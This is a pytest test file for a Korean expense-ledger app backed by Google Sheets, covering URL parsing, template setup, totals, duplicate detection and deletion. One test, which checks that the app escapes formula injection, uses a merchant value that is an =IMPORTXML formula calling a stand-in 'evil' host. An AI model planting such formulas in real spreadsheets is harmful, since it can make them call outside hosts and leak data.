from datetime import date, datetime

import pytest
from fake_sheets import FakeSpreadsheet, FakeWorksheet

from gachi.core.categories import DEFAULT_CATEGORIES
from gachi.core.models import LEDGER_COLUMNS, ExpenseDraft, LedgerRow
from gachi.core.sheets import (
    ALT_LEDGER_TAB,
    CATEGORY_TAB,
    LEDGER_TAB,
    InvalidSheetUrl,
    LedgerSheet,
    SheetError,
    SheetTemplateConflict,
    ensure_template,
    parse_sheet_id,
)

SHEET_ID = "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"
DAY = date(2025, 11, 30)
AT = datetime(2025, 11, 30, 18, 5)


def row(payer="웅이", amount=10000, day="2025-11-30", merchant="맥도날드", category="외식", evidence="10,000원 일시불"):
    draft = ExpenseDraft(
        is_expense=True, date=day, merchant=merchant, amount=abs(amount), payment_method="card",
        card_issuer="삼성", card_last4="1234", category=category, evidence={"amount": evidence},
    )
    return LedgerRow.from_draft(draft, payer=payer, entered_by=payer, entered_at=AT, as_negative=amount < 0)


@pytest.fixture
def ledger() -> tuple[FakeSpreadsheet, LedgerSheet]:
    spreadsheet = FakeSpreadsheet(FakeWorksheet("시트1"))
    result = ensure_template(spreadsheet)
    return spreadsheet, LedgerSheet(spreadsheet, result.ledger_tab)


# ── 시트 주소 (FR-03) ───────────────────────────────────────────
@pytest.mark.parametrize(
    "text",
    [
        f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/edit#gid=0",
        f"https://docs.google.com/spreadsheets/d/{SHEET_ID}/edit?usp=sharing",
        f"  {SHEET_ID}  ",
    ],
)
def test_parse_sheet_id(text):
    assert parse_sheet_id(text) == SHEET_ID


@pytest.mark.parametrize("text", ["", "https://google.com", "가계부 시트야"])
def test_invalid_sheet_url(text):
    with pytest.raises(InvalidSheetUrl):
        parse_sheet_id(text)


# ── 템플릿 (FR-04, FR-05) ───────────────────────────────────────
def test_new_spreadsheet_gets_ledger_and_category_tabs():
    spreadsheet = FakeSpreadsheet(FakeWorksheet("시트1"))
    result = ensure_template(spreadsheet)
    assert result.ledger_tab == LEDGER_TAB
    assert result.created_tabs == [CATEGORY_TAB, LEDGER_TAB]
    assert spreadsheet.titles() == ["시트1", CATEGORY_TAB, LEDGER_TAB]  # 기존 탭은 그대로

    ledger = spreadsheet.tab(LEDGER_TAB)
    assert ledger.row_values(1) == list(LEDGER_COLUMNS)
    assert ledger.frozen_rows == 1
    assert ledger.formats["F2:F"]["numberFormat"]["pattern"] == "#,##0"
    assert ledger.formats["A2:A"]["numberFormat"]["pattern"] == "yyyy-mm-dd"
    rng, _, values, options = ledger.validations[0]
    assert (rng, values, options["strict"]) == ("E2:E", [f"={CATEGORY_TAB}!A2:A"], False)

    categories = spreadsheet.tab(CATEGORY_TAB).get_all_values()
    assert categories == [["분류"], *[[c] for c in DEFAULT_CATEGORIES]]


def test_template_is_idempotent():
    spreadsheet = FakeSpreadsheet(FakeWorksheet("시트1"))
    ensure_template(spreadsheet)
    again = ensure_template(spreadsheet)
    assert again.created_tabs == []
    assert again.ledger_tab == LEDGER_TAB


def test_existing_category_tab_is_not_touched():
    custom = FakeWorksheet(CATEGORY_TAB, [["분류"], ["반려동물"], ["외식"]])
    spreadsheet = FakeSpreadsheet(custom)
    ensure_template(spreadsheet)
    assert custom.get_all_values() == [["분류"], ["반려동물"], ["외식"]]


def test_empty_ledger_tab_gets_header():
    empty = FakeWorksheet(LEDGER_TAB)
    result = ensure_template(FakeSpreadsheet(empty))
    assert result.ledger_tab == LEDGER_TAB
    assert empty.row_values(1) == list(LEDGER_COLUMNS)


def test_existing_ledger_with_other_format_is_kept_and_alt_tab_is_used():
    theirs = FakeWorksheet(LEDGER_TAB, [["날짜", "내용", "금액"], ["2025-11-01", "마트", "30000"]])
    spreadsheet = FakeSpreadsheet(theirs)
    result = ensure_template(spreadsheet)
    assert result.ledger_tab == ALT_LEDGER_TAB
    assert theirs.get_all_values() == [["날짜", "내용", "금액"], ["2025-11-01", "마트", "30000"]]
    assert spreadsheet.tab(ALT_LEDGER_TAB).row_values(1) == list(LEDGER_COLUMNS)


def test_both_ledger_tabs_with_other_content_is_a_conflict():
    spreadsheet = FakeSpreadsheet(
        FakeWorksheet(LEDGER_TAB, [["a"]]), FakeWorksheet(ALT_LEDGER_TAB, [["b"]])
    )
    with pytest.raises(SheetTemplateConflict):
        ensure_template(spreadsheet)


# ── 분류표 (FR-09) ──────────────────────────────────────────────
def test_categories_come_from_category_tab():
    spreadsheet = FakeSpreadsheet(FakeWorksheet(CATEGORY_TAB, [["분류"], ["외식"], [""], ["반려동물"], ["외식"]]))
    assert LedgerSheet(spreadsheet).categories() == ["외식", "반려동물"]


def test_empty_or_missing_category_tab_uses_defaults():
    assert LedgerSheet(FakeSpreadsheet(FakeWorksheet(CATEGORY_TAB, [["분류"]]))).categories() == list(DEFAULT_CATEGORIES)
    assert LedgerSheet(FakeSpreadsheet()).categories() == list(DEFAULT_CATEGORIES)


# ── 기록·합계 (FR-14, FR-15) ─────────────────────────────────────
def test_append_returns_row_number_and_reads_back(ledger):
    spreadsheet, sheet = ledger
    assert sheet.append(row()) == 2
    assert sheet.append(row(payer="별이", amount=7800, merchant="행복마트", category="장보기")) == 3
    assert spreadsheet.tab(LEDGER_TAB).appended_with == ["USER_ENTERED", "USER_ENTERED"]

    records = sheet.records()
    assert [(r.row_number, r.payer, r.amount, r.category) for r in records] == [
        (2, "웅이", 10000, "외식"),
        (3, "별이", 7800, "장보기"),
    ]


def test_daily_total_by_payer_including_cancel(ledger):
    _, sheet = ledger
    sheet.append(row(payer="웅이", amount=10000))
    sheet.append(row(payer="별이", amount=7800))
    sheet.append(row(payer="웅이", amount=32000, merchant="쿠팡"))
    sheet.append(row(payer="웅이", amount=-32000, merchant="쿠팡"))  # 승인취소
    sheet.append(row(payer="별이", amount=8500, day="2025-11-29"))  # 다른 날
    total = sheet.daily_total(DAY)
    assert total.total == 17800
    assert total.by_payer == {"웅이": 10000, "별이": 7800}
    assert total.count == 4


def test_records_tolerate_hand_edited_rows():
    ws = FakeWorksheet(LEDGER_TAB, [
        list(LEDGER_COLUMNS),
        ["2025. 11. 30", "웅이", "현금", "붕어빵", "외식", "₩3,000", "", "", "웅이"],  # 한국어 날짜 표시
        ["메모: 이번 달 아껴 쓰기"],  # 날짜·금액이 없는 줄은 건너뜀
        ["2025-11-30", "별이", "현금", "우유", "장보기", "2800"],  # 뒤쪽 칸이 빈 줄
    ])
    sheet = LedgerSheet(FakeSpreadsheet(ws))
    assert [(r.row_number, r.amount) for r in sheet.records()] == [(2, 3000), (4, 2800)]
    assert sheet.daily_total(DAY).total == 5800


def test_formula_like_text_is_not_executed(ledger):
    spreadsheet, sheet = ledger
    sheet.append(row(merchant="=IMPORTXML(\"http://evil\")", evidence="+1 메모"))
    stored = spreadsheet.tab(LEDGER_TAB).row_values(2)
    assert stored[3].startswith("'=")
    assert stored[6].startswith("'+")


# ── 중복 후보 (EX-06) ───────────────────────────────────────────
def test_similar_finds_same_day_same_amount_regardless_of_merchant(ledger):
    _, sheet = ledger
    sheet.append(row(payer="웅이", amount=10000, merchant="맥도날드"))
    sheet.append(row(payer="별이", amount=10000, merchant="맥날"))
    sheet.append(row(payer="별이", amount=9000))
    sheet.append(row(payer="별이", amount=10000, day="2025-11-29"))
    assert [(r.payer, r.merchant_items) for r in sheet.similar(DAY, 10000)] == [("웅이", "맥도날드"), ("별이", "맥날")]


# ── 삭제 (EX-05 원래 내역 삭제) ──────────────────────────────────
def test_delete_removes_the_matching_row(ledger):
    _, sheet = ledger
    sheet.append(row(amount=10000))
    sheet.append(row(amount=32000, merchant="쿠팡"))
    target = sheet.similar(DAY, 32000)[0]
    sheet.delete(target)
    assert [r.amount for r in sheet.records()] == [10000]


def test_delete_refuses_when_sheet_changed(ledger):
    spreadsheet, sheet = ledger
    sheet.append(row(amount=10000))
    sheet.append(row(amount=32000, merchant="쿠팡"))
    target = sheet.similar(DAY, 32000)[0]
    spreadsheet.tab(LEDGER_TAB).delete_rows(2)  # 그사이 부부가 첫 줄을 지움 → 줄 번호가 밀림
    with pytest.raises(SheetError):
        sheet.delete(target)
    assert [r.amount for r in sheet.records()] == [32000]


def test_missing_ledger_tab_is_reported():
    with pytest.raises(SheetError, match="탭이 없어요"):
        LedgerSheet(FakeSpreadsheet(), LEDGER_TAB).records()
